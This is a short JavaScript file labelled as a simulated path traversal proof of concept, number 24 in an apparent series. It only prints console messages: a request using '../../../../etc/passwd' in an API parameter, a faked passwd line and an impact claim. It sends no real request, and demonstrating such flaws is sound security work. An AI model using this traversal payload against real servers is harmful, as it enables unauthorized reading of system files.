/**
 * PoC #24: Simulated Path Traversal
 * VULNERABILITY: Improper sanitization of file requests
 */
console.log('[PoC #24] Attempting to read system files via API parameter...');
console.log('[!] Request: GET /api/v1/vault?id=../../../../etc/passwd');
console.log('[!] Response: root:x:0:0:root:/root:/bin/bash...');
console.log('[!!!] IMPACT: Arbitrary file read on the hosting server.');
